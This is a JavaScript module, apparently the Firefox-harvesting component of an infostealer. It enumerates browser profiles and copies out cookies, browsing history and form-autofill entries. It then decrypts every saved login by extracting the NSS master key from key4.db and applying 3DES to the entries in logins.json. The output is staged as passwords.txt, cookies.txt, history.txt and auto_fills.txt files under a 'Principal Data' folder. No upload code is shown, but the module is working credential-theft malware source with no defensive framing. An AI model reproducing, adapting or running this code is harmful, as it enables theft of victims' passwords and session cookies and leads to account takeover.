import fs from "fs-extra";
import path from "path";
import crypto from "crypto";
import Database from "better-sqlite3";
import { firefoxBases } from "./paths.js";
import { copyDb, write, bump, log, safeName } from "./util.js";

function pad(buf, v) {
  const n = v - (buf.length % v);
  return n === v ? buf : Buffer.concat([buf, Buffer.alloc(n)]);
}

function kdf(pw, salt, iter, len, id) {
  const u = 20, v = 8;
  const D = Buffer.alloc(v, id);
  let I = Buffer.concat([pad(salt, v), pad(pw, v)]);
  let out = Buffer.alloc(0);
  while (out.length < len) {
    let A = crypto.createHash("sha1").update(Buffer.concat([D, I])).digest();
    for (let i = 1; i < iter; i++) A = crypto.createHash("sha1").update(A).digest();
    const B = Buffer.alloc(v);
    for (let i = 0; i < v; i++) B[i] = A[i % u];
    for (let j = 0; j < I.length; j += v) for (let k = 0; k < v; k++) I[j + k] ^= B[k];
    out = Buffer.concat([out, A]);
  }
  return out.subarray(0, len);
}

function tlv(buf, off) {
  const tag = buf[off];
  let len = buf[off + 1];
  let p = off + 2;
  if (len & 0x80) {
    const n = len & 0x7f;
    len = 0;
    for (let i = 0; i < n; i++) len = (len << 8) | buf[p++];
  }
  return { tag, start: p, end: p + len, next: p + len };
}

function parsePbe(buf) {
  const outer = tlv(buf, 0);
  const alg = tlv(buf, outer.start);
  const algSeq = tlv(buf, alg.start);
  const params = tlv(buf, algSeq.next);
  const salt = tlv(buf, params.start);
  const iter = tlv(buf, salt.next);
  const data = tlv(buf, alg.next);
  const ib = buf.subarray(iter.start, iter.end);
  return {
    salt: buf.subarray(salt.start, salt.end),
    iterations: ib.readUIntBE(0, ib.length) || 1,
    ciphertext: buf.subarray(data.start, data.end)
  };
}

function des3(key, iv, data) {
  const d = crypto.createDecipheriv("des-ede3-cbc", key, iv);
  return Buffer.concat([d.update(data), d.final()]);
}

function extractMasterKey(globalSalt, blob) {
  const pbe = parsePbe(blob);
  const hp = crypto.createHash("sha1").update(globalSalt).digest();
  const plain = des3(kdf(hp, pbe.salt, pbe.iterations, 24, 1), kdf(hp, pbe.salt, pbe.iterations, 8, 2), pbe.ciphertext);
  return plain.subarray(plain.length - 24);
}

function decryptLogin(masterKey, value) {
  const [b64, b64iv] = String(value).split("|");
  const pbe = parsePbe(Buffer.from(b64, "base64"));
  return des3(kdf(masterKey, pbe.salt, pbe.iterations, 24, 1), Buffer.from(b64iv || "", "base64"), pbe.ciphertext)
    .toString("utf8")
    .replace(/\x00+$/, "");
}

async function doProfile(name, dir) {
  const label = safeName(path.basename(dir));
  const dest = `Principal Data/${safeName(name)}/${label}`;

  const ck = path.join(dir, "cookies.sqlite");
  if (fs.existsSync(ck)) {
    const db = await copyDb(`.tmp/fx-${label}-cookies.sqlite`, ck);
    if (db) {
      const lines = [];
      try {
        const d = new Database(db, { readonly: true });
        for (const r of d.prepare("SELECT host,name,value,path,expiry,isSecure FROM moz_cookies").all()) {
          lines.push([r.host, r.host.startsWith(".") ? "TRUE" : "FALSE", r.path, r.isSecure ? "TRUE" : "FALSE", r.expiry || 0, r.name, r.value].join("\t"));
          bump("cookies");
        }
        d.close();
      } catch {}
      if (lines.length) await write(`${dest}/cookies.txt`, lines.join("\n"));
      await fs.remove(db);
    }
  }

  const ph = path.join(dir, "places.sqlite");
  if (fs.existsSync(ph)) {
    const db = await copyDb(`.tmp/fx-${label}-places.sqlite`, ph);
    if (db) {
      const out = [];
      try {
        const d = new Database(db, { readonly: true });
        for (const r of d.prepare("SELECT url,title FROM moz_places WHERE title IS NOT NULL LIMIT 2000").all()) {
          out.push(`${r.url} | ${r.title}`);
          bump("history");
        }
        d.close();
      } catch {}
      if (out.length) await write(`${dest}/history.txt`, out.join("\n"));
      await fs.remove(db);
    }
  }

  const fh = path.join(dir, "formhistory.sqlite");
  if (fs.existsSync(fh)) {
    const db = await copyDb(`.tmp/fx-${label}-form.sqlite`, fh);
    if (db) {
      const out = [];
      try {
        const d = new Database(db, { readonly: true });
        for (const r of d.prepare("SELECT fieldname,value FROM moz_formhistory LIMIT 500").all()) {
          out.push(`${r.fieldname}: ${r.value}`);
          bump("autofills");
        }
        d.close();
      } catch {}
      if (out.length) await write(`${dest}/auto_fills.txt`, out.join("\n"));
      await fs.remove(db);
    }
  }

  const logins = path.join(dir, "logins.json");
  const key4 = path.join(dir, "key4.db");
  if (!fs.existsSync(logins) || !fs.existsSync(key4)) return;

  const db = await copyDb(`.tmp/fx-${label}-keys.db`, key4);
  if (!db) return;
  try {
    const d = new Database(db, { readonly: true });
    const meta = d.prepare("SELECT item1 FROM metadata WHERE id='password'").get();
    const priv = d.prepare("SELECT a11 FROM nssPrivate LIMIT 1").get();
    d.close();
    if (!meta || !priv?.a11) return;

    const masterKey = extractMasterKey(Buffer.from(meta.item1), Buffer.from(priv.a11));
    const json = JSON.parse(await fs.readFile(logins, "utf8"));
    const out = [];
    for (const l of json.logins || []) {
      try {
        out.push(`URL: ${l.hostname}\nUSER: ${decryptLogin(masterKey, l.encryptedUsername)}\nPASS: ${decryptLogin(masterKey, l.encryptedPassword)}\n`);
        bump("passwords");
      } catch (e) {
        log(`firefox login: ${e.message}`);
      }
    }
    if (out.length) await write(`${dest}/passwords.txt`, out.join("\n"));
  } catch (e) {
    log(`firefox ${label}: ${e.message}`);
  } finally {
    await fs.remove(db).catch(() => {});
  }
}

export async function collectFirefox() {
  for (const { name, dir } of firefoxBases()) {
    const profDir = path.join(dir, "Profiles");
    const root = fs.existsSync(profDir) ? profDir : dir;
    if (!fs.existsSync(root)) continue;
    for (const e of await fs.readdir(root, { withFileTypes: true }).catch(() => [])) {
      if (e.isDirectory()) await doProfile(name, path.join(root, e.name));
    }
  }
}